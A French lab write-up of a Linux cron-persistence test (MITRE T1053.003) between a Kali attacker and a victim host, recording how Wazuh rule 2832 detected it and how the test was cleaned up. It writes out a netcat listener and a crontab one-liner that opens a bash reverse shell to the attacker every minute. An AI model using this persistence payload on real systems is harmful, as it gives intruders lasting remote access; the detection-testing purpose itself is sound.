# Attaque : persistance par cron (Linux)

## Résumé

| Champ | Valeur |
|---|---|
| Technique MITRE | T1053.003 (Scheduled Task/Job : Cron) |
| Machine attaquante | Kali (192.168.22.171) |
| Machine victime | Victim-linux (192.168.22.169) |
| Date du test | 10/12/2026, ~09:53 |
| Résultat | Détectée par Wazuh |

## Principe

Un attaquant déjà présent sur la victime Linux pose une tâche cron pour
revenir automatiquement, même si son accès initial est coupé. La tâche
ouvre un reverse shell vers Kali à intervalle régulier (persistance).

## Déroulement

1. Sur Kali, mise en écoute : `nc -lvnp 4444`
2. Accès à la victime en SSH (simule l'attaquant déjà entré).
3. Ajout de la tâche cron sur la victime :
   ```
   (crontab -l 2>/dev/null; echo "* * * * * bash -i >& /dev/tcp/192.168.22.171/4444 0>&1") | crontab -
   ```
4. À chaque minute, la victime se reconnecte à Kali : persistance confirmée.

## Détection Wazuh

- Détectée par la règle d'origine Wazuh **2832** « Crontab entry changed »
- Niveau : 5
- Agent : Victim-linux
- Aucune règle personnalisée n'est nécessaire : Wazuh surveille déjà les
  modifications de crontab par défaut.

## Nettoyage

Après le test, sur la victime :
```
crontab -r
crontab -l
```
Et fermeture de l'écouteur `nc` sur Kali (Ctrl+C).
